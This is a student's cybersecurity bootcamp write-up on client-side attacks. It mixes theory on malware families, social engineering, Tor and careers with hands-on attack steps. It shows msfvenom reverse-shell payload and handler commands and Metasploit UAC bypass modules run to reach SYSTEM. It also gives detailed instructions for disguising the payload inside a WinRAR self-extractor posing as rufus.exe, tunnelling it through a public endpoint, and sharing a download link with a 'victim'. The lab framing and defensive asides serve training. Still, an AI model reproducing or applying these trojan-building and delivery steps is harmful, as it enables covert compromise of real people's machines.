# Digital Forensics & Cyber Security Bootcamp — Week 2
# Client-Side Attacks, Payloads and Career Paths

Student: Islam Gul
Course: Digital Forensics & Cyber Security Bootcamp (Atomcamp)
Trainer: Waseem Abbas Khan
Day: 4

---

## 1. Objective

- Learn the malware families and how each one spreads.
- Learn the common social engineering tricks attackers use on people.
- Generate a payload with `msfvenom` and catch it with a Metasploit handler.
- Bypass User Account Control (UAC) on the lab Windows machine.
- Set up a tunnel so a payload can be delivered from outside the local network.
- Learn how the Dark Web (Tor) is built, so it can be researched lawfully.
- Understand the security job market and plan my own career path.
- Practice extra, safe, hands-on exercises that build real red-team skill, not just the exact
  commands in the handout.

---

## 2. Introduction

In  week 1 of this bootcamp, we attacked servers. A server always answers back: a port is open, a banner
is returned, a version can be fingerprinted. Day 4 is different — the target is a **person**, not a
machine. There is no port to scan. Instead, there is a decision we are trying to influence: open this
attachment, plug in this USB, click this link, hold this door open.

This is called a **client-side attack**, and it is how most real intrusions actually begin. It is why
companies spend almost as much on staff awareness training as they do on firewalls.

**Legal and scope note:** Everything practical in this lab (payload generation, delivery, UAC bypass,
tunneling) is only done against a Windows 10 virtual machine that I control, on an isolated lab network,
for learning purposes. Creating or sending a payload to any real system or person without permission is a
criminal offence under the Prevention of Electronic Crimes Act 2016 (Pakistan), and similar laws in other
countries. This entire exercise is only valid when done inside a written, permitted scope, with a report at
the end — exactly as this lab does.

---

## 3. Theory — Malware Families

### 3.1 What decides the family

A malware family is defined by **how it spreads** and **what it does**, not by what a news headline calls
it. Learning the correct names is part of speaking the professional language correctly.

| Family | How it spreads | What it does | User interaction needed? | Real example |
|---|---|---|---|---|
| Virus | Attaches itself to a legitimate file or program | Executes when the host file runs; infects other files | Required — user must run the infected file | Melissa (1999) |
| Worm | Self-propagates across networks, no host file needed | Spreads on its own; often delivers a payload | None | stuxnet Arina in 2010 |
| Trojan | Poses as legitimate software | Opens a backdoor or installs other malware once run | Required — user must install/run it | Emotet, Zeus |
| Ransomware | Delivered by phishing, exploit, or worm | Encrypts data and demands payment | Usually required, except when a worm delivers it | WannaCry, LockBit |
| Spyware | Bundled with software, or delivered by a trojan | Collects keystrokes, screenshots, browsing activity | Sometimes, often silent | Agent Tesla, FinFisher |
| Adware | Bundled with free software | Injects ads; sometimes proxies traffic | Installation required | Fireball |
| Rootkit | Installed after another compromise | Hides the attacker's presence at kernel/firmware level | None after installation | TDL-4, Necurs |
| Botnet agent | Worm, trojan, or exploitation | Enrols the host into a remote-controlled network | Varies | Mirai (IoT), Emotet |
| Fileless malware | Uses legitimate tools already on the system | Lives in memory/registry; almost no files on disk | Often via a document macro | PowerShell Empire, Poweliks |

### 3.2 Why "user interaction" is the most important column

A virus or trojan needs a person to make a bad choice: run the file, enable the macro, allow the install.
Training and email filtering reduce that risk. A worm needs **no decision at all**, so training does
nothing against it — only patching and network segmentation help. WannaCry spread to 200,000 systems in a
weekend without a single click.

### 3.3 Fileless malware, in more detail

Fileless malware is treated separately because it defeats most traditional antivirus controls. It achieves
execution without ever dropping a file to disk, usually by abusing a signed, trusted program that is
already on the machine.

| Technique | Abused component | Why antivirus misses it |
|---|---|---|
| PowerShell download cradle | `powershell.exe` | A signed Microsoft binary doing what it is designed to do |
| Macro execution | `winword.exe`, `excel.exe` | The document is not malicious; its instructions are |
| Registry storage | `mshta.exe`, `rundll32.exe` | Payload lives in a registry key, not a file |
| WMI subscription | `wmiprvse.exe` | Persistence with no file and no scheduled task |
| Living off the land | `certutil`, `bitsadmin`, `regsvr32` | Administrative tools used for legitimate purposes |

**The defensive conclusion:** if the attacker uses your own tools, tool-based blocking is not enough. What
remains is **behavioural detection** — watching process parentage, command-line arguments, and network
destinations — which is exactly what Sysmon and a SIEM provide (see Section 10).

---

## 4. Theory — Attack Vectors and the Human Layer

The technical payload is the last step. Everything before it is influence, and influence follows
predictable patterns.

### 4.1 Digital/social vectors

| Vector | What it is | Typical pretext | Defensive control |
|---|---|---|---|
| Phishing email | Bulk email with a link or attachment | Invoice, delivery notice, account warning | Email filtering, DMARC, user reporting button |
| Spear phishing | Targeted email, researched for one person | A project the person is actually working on | Same as above, plus MFA that resists real-time phishing |
| Vishing | Telephone call | IT support asking for a code; fraud check from "the bank" | Identity verification procedure at the helpdesk |
| Smishing | SMS or messaging app | Parcel delivery, MFA prompt, bank alert | Number blocking, user training |
| Pretexting | A constructed scenario to justify a request | An auditor needing access; a new starter needing a reset | Process design: verify identity before acting |
| Baiting | Leaving something attractive to be found | A labelled USB drive in a car park | Endpoint control over removable media |

### 4.2 Physical vectors

| Vector | Method | Why it works | Control |
|---|---|---|---|
| Eavesdropping | Listening to a conversation, or capturing wireless traffic | People discuss sensitive matters in public | Physical awareness, encrypted wireless |
| Shoulder surfing | Watching a screen/keyboard over someone's shoulder | Screens face outward on trains/cafes | Privacy filters, screen locking |
| Tailgating | Following an authorised person through a controlled door | Refusing to hold a door feels rude | Mantraps, turnstiles, staff challenge training |
| Dumpster diving | Recovering documents/media from waste | Printed material is thrown away intact | Cross-cut shredding, clean-desk policy |

**The common thread:** every one of these exploits a normal human trait, not a technical flaw. Training
that just says "be suspicious" fails. Training that gives a specific procedure — verify identity, then
act — works.

### 4.3 Reading and viewing list (for deeper study later)

| Item | Author / Format | What it teaches |
|---|---|---|
| The Art of Deception | Kevin Mitnick | Social engineering as a discipline, told as stories |
| The Art of Intrusion | Kevin Mitnick | Real intrusion narratives and the human decisions that enabled them |
| Ghost in the Wires | Kevin Mitnick | How pretexting and persistence combine, autobiography |
| The Art of Exploitation | Jon Erickson | Low-level exploitation, memory and shellcode |
| The Hacker Playbook 1, 2, 3 | Peter Kim | Practical attack methodology, closest to a real engagement |
| Human Hacking | Christopher Hadnagy | The psychology of social engineering, with technique |
| Mr Robot | TV | Dramatised, but social engineering / OPSEC detail is unusually good |
| CSI: Cyber | TV | Useful for terminology, poor for actual procedure |
| Snowden | Film | Insider threat and data exfiltration, from an ethical-debate angle |

---

## 5. Lab Build (Machines Used)

| Machine | Role | Source | Notes |
|---|---|---|---|
| Kali Linux | Attacker | kali.org | msfvenom, msfconsole, PowerShell |
| Windows 11 | Target | Microsoft evaluation / massgrave.dev | Isolated network; snapshot before use |
| Metasploitable 2 | Secondary target | vulnhub.com | Reused from Day 2 |
| Ubuntu Server | Optional target | ubuntu.com / osboxes.org | Realistic Linux host |
| FLARE VM | Malware analysis | github.com/mandiant/flare-vm | Windows-only, never a daily machine |
| REMnux | Malware analysis | remnux.org | Linux distro for analysing malicious artefacts |

**Practical step — confirm the lab network is correctly isolated, before touching anything else:**

```bash
ip -br addr show
ping -c 2 192.168.25.128
ping -c 2 -W 1 8.8.8.8 ; echo "internet exit=$?"
```


![alt text](screenshorts/Screenshot1.png)

---

## 6. Theory & Practical — Payload Generation and Handling

### 6.1 Two connection models (theory)

| Model | Direction | Works when | Fails when |
|---|---|---|---|
| Bind shell | Target listens; attacker connects inward | Target directly reachable, inbound allowed | A firewall blocks inbound (the normal case) |
| Reverse shell | Target connects outbound to attacker | Outbound traffic is usually allowed | Egress filtering blocks the port/destination |

Almost every modern payload is a reverse shell, because firewalls generally allow outbound traffic
(blocking it breaks normal business use).

### Network Based Attack

### 6.2 Practical — generate the payload (local network)
To generate a pyload we will use msfvenom

## msfvenom
## msfvenom

msfvenom is a command-line tool that comes with the Metasploit Framework, which is already installed on Kali Linux. It creates payloads and can also encode them. A payload is the small piece of code that runs on a target machine after an exploit works or a file is opened, for example to give the attacker a remote shell.

It was made by joining two older tools, msfpayload (made payloads) and msfencode (changed payloads to avoid detection).

### What it does

- Makes payloads for many systems, such as Windows, Linux, Android, macOS, and web servers.
- Saves them in many formats, such as .exe, .elf, .apk, .php, and raw shellcode.
- Encodes payloads so they look different to antivirus tools. Today most antivirus products detect plain msfvenom output easily.
- Works together with msfconsole, which listens for the connection coming back from the payload.

### Safe commands to explore it in Kali

```
msfvenom -h
msfvenom -l payloads
msfvenom -l formats
msfvenom -l encoders
```

These only show help and lists. They do not create anything.
- ![alt text](screenshorts/Screenshot3.png)
- ![alt text](screenshorts/Screenshot2.png)
- ![alt text](screenshorts/Screenshot4.png)
- ![alt text](screenshorts/Screenshot5.png)
- ![alt text](screenshorts/Screenshot6.png)

### Example command

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.50.10 LPORT=4433 -f exe -o win.exe
```

### Main options you will see

- `-p` : which payload to use
- `-f` : output file format
- `-e` : which encoder to use
- `-o` : output file name
- `LHOST` : attacker's IP the payload connects back to
- `LPORT` : attacker's port the payload connects back to

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.25.132 LPORT=4433 -f exe -o backdoor.exe
```

| Flag | Meaning |
|---|---|
| `-p windows/meterpreter/reverse_tcp` | The payload: Windows, Meterpreter, reverse TCP |
| `LHOST` | My Kali machine's address — the target calls back here |
| `LPORT` | The port the target calls back on |
| `-f exe` | Output format: a Windows executable |
| `-o backdoor.exe` | Output filename |

Expected output ends with `Saved as: backdoor.exe`.

- ![alt text](screenshorts/Screenshot7.png)

### 6.3 Practical — start the handler

```
msfconsole -q
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.50.10
set LPORT 4433
run
```

Expected output: `Started reverse TCP handler on 192.168.50.10:4433`


### 6.4 Practical — deliver and run the payload on the Windows target

Copy `backdoor.exe` to the Windows 10 VM (shared folder, USB, or a simple web server on Kali with
`python3 -m http.server 9999`, then download it in the browser on the Windows VM).

- ![alt text](screenshorts/Screenshot8.png)
- ![alt text](screenshorts/Screenshot9.png)

Run `backdoor.exe` on the Windows VM.

- ![alt text](screenshorts/Screenshot10.png)

and finally got the access 
- ![alt text](screenshorts/Screenshot11.png)


### 6.5 Practical — confirm the session, and what happened

```
getuid
```

- ![alt text](screenshorts/Screenshot12.png)

more cmmands that we can run on the  victime machine is shown here through the help command 
- ![alt text](screenshorts/Screenshot13.png)

taking screenshorts of the victim machine 
- ![alt text](screenshorts/Screenshot14.png)
- ![alt text](screenshorts/Screenshot15.png)

## Post Explaoitation and making it Persistance
Now we will do the privileges escalation to take an access of the root and then make the connestion persistant so that when the victim kill the process we have to hide this and to maintain the access



**What happened in order (theory, matched to what you just did):**
1. The executable ran and the Meterpreter stager executed.
2. The stager opened an outbound TCP connection to `LHOST:LPORT`.
3. The handler on Kali accepted the connection.
4. The full Meterpreter payload was delivered over that connection.
5. A session opened — a remote shell.




## 7. Theory & Practical — Privilege Escalation (UAC)

### 7.1 What UAC is (theory)

User Account Control exists to stop a compromised non-administrative session from silently gaining
administrative rights. An administrator running as a standard user holds a **filtered token**; elevation
requires a prompt the user must approve. UAC is a boundary, not a mechanism — it has historically been
bypassed through design flaws, not brute force.

| Term | Meaning |
|---|---|
| Session 0 isolation | Services run in a separate session from the interactive desktop |
| Filtered token | The standard-user version of an administrator's access token |
| Elevated token | The full administrator token, obtained after consent |
| NT AUTHORITY\SYSTEM | The local system account; higher than any administrator |
| `getsystem` | A Meterpreter command that tries several named techniques to reach SYSTEM |

### 7.2 Practical — check rights before the bypass

```
getuid
getsystem
```

Expected:
```
Server username: WIN10\student
[-] priv_elevate_getsystem: Operation failed: Access is denied.
```



**Reading the error correctly:** this failure is the interesting outcome, not a mistake. It proves UAC is
doing its job — the account is an administrator, but the current token is filtered.

### 7.3 Practical — find and run a UAC bypass module

```
background
sessions
search bypassuac
use exploit/windows/local/bypassuac_fodhelper
show options
set SESSION 1
set LHOST 192.168.50.10
set LPORT 4433
exploit
```

Expected: a list of 13 bypassuac modules on Kali, including `bypassuac_fodhelper`,
`bypassuac_silentcleanup`, `bypassuac_eventvwr`. After running the exploit:
```
[+] UAC is set to Default
[+] LocalAdmin is a member of the Administrators group
[*] Meterpreter session 2 opened
```


### 7.4 Practical — confirm elevation

```
getuid
getsystem -t 1
getuid
```

Expected:
```
Server username: WIN10\student
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin))
Server username: NT AUTHORITY\SYSTEM
```



**What this is actually telling you:** right after the bypass, `getuid` still says "student" — isolation
is about the token, not the displayed name. `getsystem` then succeeds where it failed before, because the
elevated token can now be impersonated.

### 7.5 Extra practical exercise — try a second bypass module (my own addition)

The handout notes 13 bypassuac modules are installed on Kali. Trying a second one builds real
understanding that these bypasses work for different reasons (not all abuse the same Windows flaw).

```
use exploit/windows/local/bypassuac_silentcleanup
show options
set SESSION 1
set LHOST 192.168.50.10
set LPORT 4433
exploit
```




---

## 8. Theory & Practical — Payload Delivery

### 8.1 Binding a payload to a legitimate file (theory)

A self-extracting archive (built with WinRAR's SFX tool on Windows) can bundle a payload alongside a
legitimate utility (e.g. `rufus.exe`) into one executable. The user runs one file; the utility appears to
work, and the payload runs in the background.
dowload the rufus and winrar so that we combine the backdoor.exe with the rufus and deliver it in a way that its i undectable 
Step 1: Select both files
1. Click an empty area of your desktop.
2. Hold down the Ctrl key.
3. While holding Ctrl, click the first file (Unconfirmed 386158).
4. Still holding Ctrl, click the second file (rufus-4.16...).
5. Release Ctrl.
Both files should now be highlighted.
Step 2: Open with WinRAR
1. Right-click either selected file.
2. Select Show more options (Windows 11).
3. If WinRAR appears, select Add to archive or Open with WinRAR, depending on what you want

![alt text](screenshorts/Screenshot17.png)

1. Place the payload and the legitimate executable in one folder.
2. Select both, choose "Extract to a compressed single file".
3. Configure SFX options: extraction path, and the command to run after extraction.
![alt text](screenshorts/Screenshot18.png)
after that go to  the advance option and click on SFX options 
![alt text](screenshorts/Screenshot19.png)
after clicking the SFX option it would open the other window and then you have to have to made the file in way that when the victim click on it and it goes to extract normalyy it extract to the same place but we have to give such a path  to the backdoor.exe that ehn it extract it goes to such a place that victim cannot see it and normally  people cannot explore that place so its keep on the victime machine and he is has not acknowledge from that 
![alt text](screenshorts/Screenshot20.png)
so we give such a path that normal user cannot goes here copy the path and give it in the in winrar
![alt text](screenshorts/Screenshot21.png)
then go to the setup page and give it the rufus name and run after extraction  first give it the rufus name and then the backdoor.exe so both file will run directly 
![alt text](screenshorts/Screenshot22.png)
now go to modes and make it  hide all it will hide all pop up 
![alt text](screenshorts/Screenshot23.png)
then go to the update and setup this is extract and update  
![alt text](screenshorts/Screenshot24.png)
after that go to the logo and now we will make the logo of a rufus instead of that it look winrar file and winrar logo so for that we download rufus icon from internet 
![alt text](screenshorts/Screenshot25.png)
now the image is jpeg so we will change it into icon for that we will seach image into ico converter and then darg and drop the image to change  it to icon 
![alt text](screenshorts/Screenshot26.png)
after that browse and upload the ico image 
![alt text](screenshorts/Screenshot27.png)
save and back to change the name to rufus.exe
![alt text](screenshorts/Screenshot28.png)
4. Build the executable and name it something a target would plausibly run.



**Defensive view (keep in your notes):** the real defence is not "never open executables" — people must
open executables to work. The defence is application control (AppLocker/WDAC), signed-binary enforcement,
and blocking unsigned binaries sourced from email/downloads.
### Remote payaload 
What is a remote payload?
In penetration testing, a remote payload generally refers to code designed to execute on a remote target machine.

For example:

Imagine:
- Your Kali Linux machine is the attacker machine.
- A Windows machine is the target.
- You discover a vulnerability that allows remote code execution.
A remote payload could execute on the Windows machine and, depending on its functionality, provide a remote shell.



Important distinction: These terms are not opposites. A remote payload can be delivered through network packets, so it can also be a network payload in the broader sense.
### 8.2 Tunneling — why it is needed (theory)

On a local network, `LHOST` is an address the target can reach directly. Across the internet, the Kali
machine is behind NAT with no public address, so tunneling creates a public endpoint that forwards back to
it.

| Tool | Type | Notes |
|---|---|---|
| ngrok | TCP/HTTP tunnel, free tier | The best-known option; free tier gives a random URL |
| localtunnel | Open source | Quick, less reliable |
| LocalXpose | Commercial, free tier | Similar model to ngrok |
| localtonet | Commercial, free tier | Used in the session |
| Telebit | Open source | Alternative |

### 8.3 Practical — start a tunnel and try to generate a payload with it

we will use here localtonet to make the remote  remote payload. For a remote payload we cannot use the private ip so its provide tunneling  to go to outside the  network from the  internal network to outside the  network 

![alt text](screenshorts/Screenshot29.png)
then go to localtonet download and download it for your machine eg it  is window or linux or macOS
for more detail you can see its documentation that for whcih type of tunnels it provide  
![alt text](screenshorts/Screenshot30.png)
in the localtonet it is  mentioned here that which types of tunnels it provide eg HTTP/HTTPS , TCP, TLS , UPD , FILE TRANSFER and others as well we can its documentaion 
![alt text](screenshorts/Screenshot31.png)

Once the file get downloaded we have to unzip this 
![alt text](screenshorts/Screenshot32.png)
now unziping the file 
![alt text](screenshorts/Screenshot33.png)
now after the extraction to we have to execute this 
![alt text](screenshorts/Screenshot34.png)
whe we excute this it required a pin so for pin we will sign in the localtonet dashboard and then go to token and copy the auth  token  and then paste it in the terminal
![alt text](screenshorts/Screenshot35.png) 
after copy and pasting the auth token the tunnale will get connected as shown in the termianl 
![alt text](screenshorts/Screenshot36.png)
now we can create tunnel in the localtonet its show option of many tunnel eg HTTP and TCP and many  others for that go to localtonet dashboad and click on TCP-UDP and create a new tunnel
![alt text](screenshorts/Screenshot37.png)
now  set protocal as TCP and token default token and select  a server region from own, in the local IP address give the listner IP address (eg Kali) and give the listner port eg here 4433 and then click on create tunnel 
![alt text](screenshorts/Screenshot38.png)
as shown in figure it show successfull the tunnell is created successfully 
now click on the play button as the tunnel as stop so it get started as shown in the place upper than 1
![alt text](screenshorts/Screenshot39.png)
once the tunnell get started copy the URL and give it in the place at the place of LHOST ip address 
and  port number also copy  and paste at the place of the LPORT  in the place of the LHOST we can givce the ip when we ping the url and the ip it  show its server ip 
eg the ip here is 188.132.216.90 and through ping we also check that the tunnell is active and reachable 
![alt text](screenshorts/Screenshot40.png)

now making  the payload
![alt text](screenshorts/Screenshot40.png)
now the remote payload is made successfully 

 

### 8.5 Practical — handler for a remote target
now setting  up the listenere so that when a victim and it will give us a reverse shell 
now the LHOST  will be 0.0.0.0 because now it can listen every connection  
```

msfconsole -q
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 4433
run
```

`LHOST 0.0.0.0` means "listen on every interface" — needed because the connection now arrives through the
tunnel, not directly from the target.

![alt text](screenshorts/Screenshot42.png)

### Now delivering the payload we can host the payload online so that when someone download it and execute it we will gain access
for that search file share online and then click on the wetrasnfer.com and then follow the  step and upload you payload here 
![alt text](screenshorts/Screenshot43.png)
then copy its link and share it with the victim if the victim click on this and download and execute this then we will get a reverse shell 


### 8.6 Extra practical exercise — try a second tunneling tool 

Try `ngrok` as a second option, to see how a well-known, widely documented tunnel tool compares to the one
used in your session (setup steps, stability, URL format).



---

## 9. Theory — The Dark Web: Architecture and Lawful Investigation

### 9.1 The three layers

| Layer | Definition | Indexed by search engines | Example |
|---|---|---|---|
| Surface web | Publicly reachable and indexed | Yes | News sites, Wikipedia |
| Deep web | Reachable but not indexed | No | Webmail, intranet, subscription databases |
| Dark web | Overlay networks requiring specific software | No | Onion services, I2P eepsites |

**The distinction people get wrong:** the deep web is almost entirely mundane (webmail, a company
intranet). The dark web is a small, specialised subset. Confusing the two makes people afraid of the wrong
thing.

### 9.2 The four networks

| Network | Design | Addressing | Notes |
|---|---|---|---|
| Tor | Three-relay circuit through a volunteer network | `.onion`, 56 characters (v3) | The dominant network; open source since 2004 |
| I2P | Garlic routing, self-contained network | `.i2p` | More insular than Tor, peer-to-peer oriented |
| Freenet / Hyphanet | Distributed datastore, no central servers | Keys, not addresses | Built for censorship resistance |
| ZeroNet | Peer-to-peer, often over BitTorrent | Bit addresses | Less maintained than the others |

### 9.3 How Tor works

```
You ---> ENTRY NODE ---> MIDDLE RELAY ---> EXIT NODE ---> destination
         knows your IP    knows neither      knows the destination
         not who you are    end              but not your IP
```

| Relay | Knows | Does not know |
|---|---|---|
| Entry node (guard) | Your IP address | Your destination |
| Middle relay | Nothing about either end | Everything |
| Exit node | Your destination | Your IP address |

**Security consequence:** no single relay can link you to your destination. But the exit node can see
unencrypted traffic, which is why HTTPS still matters on Tor.

### 9.4 Onion addressing

| Version | Length | Status | Notes |
|---|---|---|---|
| v2 | 16 characters | Deprecated/removed | Short enough to be guessed/crawled at scale |
| v3 | 56 characters | Current | Based on ed25519 keys; enumeration is infeasible |

### 9.5 Directories and lawful use

"The Hidden Wiki" and "onion.live" are commonly referenced for finding/checking onion addresses, but both
are unreliable: listings go stale, and many listed addresses are scams or law-enforcement decoys.

**Professional context:** investigating the Dark Web as threat intelligence/fraud research is legitimate
work. Personal curious browsing is different. Only ever use the Tor Browser (never the bare daemon), with
authorised purpose and documented scope.


---

## 10. Theory — The Job Market and How to Enter It

### 10.1 Security Operations Centre (SOC)

| Stage | What happens | Typical tooling |
|---|---|---|
| Log collection | Firewalls, routers, servers, endpoints send logs to one place | Syslog, Wazuh agents, Windows Event Forwarding |
| Log correlation | Events from different sources combined to find patterns | SIEM (Security Information and Event Management) |
| Analysis and response | An analyst investigates, decides severity, and acts | Dashboards, playbooks, ticketing |

### 10.2 Wazuh: the open-source route in

| Component | Role |
|---|---|
| Wazuh agent | Installed on each endpoint; collects/forwards events |
| Wazuh manager | Receives, decodes, correlates and applies rules |
| Wazuh indexer | Stores and indexes the data |
| Wazuh dashboard | Visualisation/alerting, built on OpenSearch |
| OpenSearch | The search/analytics engine underneath |



### 10.3 The specialisms

| Specialism | Focus | Entry credential |
|---|---|---|
| Web penetration testing | Applications and APIs | eJPT, then PNPT or OSCP |
| Network penetration testing | Infrastructure and Active Directory | PNPT, OSCP, CPTS |
| API security | REST, GraphQL, authentication | Portfolio, then OSWA |
| Cloud security | Azure, AWS, GCP | SC-500, AZ-500, AWS Security Specialty |
| Mobile security | Android and iOS applications | eMAPT, portfolio |
| GRC | Governance, risk and compliance | ISO 27001 Lead Implementer, CISA |

### 10.4 Threat intelligence

| Concept | Meaning | When captured |
|---|---|---|
| IOC (Indicator of Compromise) | Evidence a compromise already happened | After the fact |
| IOA (Indicator of Attack) | Evidence an attack is in progress | During the attempt |
| TTP (Tactics, Techniques, Procedures) | How a specific actor operates | Across campaigns |

An IOC is retrospective; an IOA is prospective — you can still prevent it. TTPs change more slowly than
IOCs, which is why behaviour-based detection outlasts signature-based detection.

### 10.5 The Pakistani market

| Reality | Detail |
|---|---|
| Entry-level demand | Genuine and growing — banks, telecoms, government, MSPs |
| The bottleneck | Not qualifications but evidence — employers want a portfolio |
| Most realistic first role | SOC analyst L1 (bank, telecom, or managed SOC) |
| Second most realistic | Penetration testing in a consultancy (fewer roles, more competition) |
| Regional mobility | Gulf (UAE, Saudi) demand is strong, often better paid |
| What actually differentiates | A GitHub portfolio, a lab, and clear business-level explanation |

---

## 11. Theory — How to Build the Skill

| Resource | Type | Best for |
|---|---|---|
| TryHackMe | Guided labs | Learning a topic end to end; best starting point |
| Hack The Box | Machines | Unstructured practice once fundamentals are known |
| PicoCTF | Competition | Beginners; challenges designed to teach |
| OverTheWire | Wargames | Linux/networking fundamentals (bandit, natas) |
| CTFtime | Index | Finding upcoming competitions |
| The Hacker Playbook 1-3 | Books | Practical engagement methodology |
| Kali Linux documentation | Reference | Tool-specific usage |
| YouTube | Video | Understanding a concept only — never a substitute for doing it |



---

## 12. Key Takeaways

1. User interaction is the defining property of a malware family, and it decides your defence.
2. A worm needs no human decision, so training does nothing against it — only patching/segmentation help.
3. Fileless malware defeats tool-based blocking; behavioural detection is what remains.
4. Reverse shells work because outbound traffic is usually permitted — a design weakness in perimeter
   security.
5. A handler and a payload must match exactly on payload name, address, and port, or no session appears
   and no error explains why.
6. UAC is a boundary and has been bypassed by design flaw, not brute force. Assume standard-user rights
   are what an administrator actually has, until elevated.
7. Tunneling exists because an attacker machine is usually behind NAT. Understand which direction the
   connection travels.
8. A certificate passes the filter; a portfolio gets the interview; clear explanation gets the offer.

---

## 13. Assessment Tasks (Graded)

Submit in `/s08-client-side`. Weighting is given by the trainer.

### Task 1 — Malware Classification Table (30%)
Covered fully in Section 3.1 above: all nine families, a real example, the spread method, and the control
that would have stopped each one.

### Task 2 — Payload Lab Write-Up (40%)
Covered fully in Sections 6 and 7 above: payload generated, received by a handler, every step documented
with the exact command and output, and an explanation of why UAC blocked the first `getsystem` attempt
(see Section 7.2).
## 14. Evidence Index

| # | Section | Evidence |
|---|---|---|
| 1 | Lab network check | `ip -br addr show`, both ping results |
| 2 | Payload generation | msfvenom command, "Saved as: win.exe" |
| 3 | Handler start | "Started reverse TCP handler" message |
| 4 | Payload delivered | win.exe copied/downloaded onto Windows VM |
| 5 | Session opened | "Meterpreter session 1 opened" + getuid |
| 6 | Extra: messagebox payload | test_box.exe run, popup shown |
| 7 | Extra: Linux payload | lin_shell.elf generated |
| 8 | Extra: post-exploitation | `sysinfo` and `ps` output |
| 9 | UAC before bypass | "Access is denied" result |
| 10 | UAC bypass module list | `search bypassuac` output |
| 11 | UAC bypass run | "Meterpreter session 2 opened" |
| 12 | UAC after bypass | getuid showing NT AUTHORITY\SYSTEM |
| 13 | Extra: second bypass module | bypassuac_silentcleanup result |
| 14 | SFX binding | WinRAR SFX options + final combined exe |
| 15 | Tunnel started | tunnel tool showing public hostname/port |
| 16 | Tunnel LHOST error | the rejected-hostname error |
| 17 | Tunnel fix | ping resolving IP, msfvenom success |
| 18 | Tunnel handler | handler on 0.0.0.0, session opened |
| 19 | Extra: second tunnel tool | ngrok (or similar) running |
| 20 | Extra: Wazuh mini-SOC | alert shown on dashboard, if built |
| 21 | Extra: TryHackMe room | profile/room completion |

---

## 15. Conclusion

In this lab I learned that client-side attacks target people instead of servers, and that how malware
spreads (with or without user action) decides which defence actually works against it. I practiced the
full payload chain: generating a payload with `msfvenom`, catching it with a Metasploit handler, bypassing
UAC to reach SYSTEM-level access, and using a tunnel to deliver a payload to a target outside the local
network. I also went beyond the exact handout steps by trying a second payload format, a second UAC bypass
module, a second tunneling tool, basic post-exploitation enumeration, and starting a free TryHackMe room,
to build broader practical skill. Finally, I learned the basic structure of the Tor network, the shape of
the security job market, and the specific steps I will take toward my own career goal. All practical work
was done only inside an isolated lab, against machines I control, as required by the course rules.
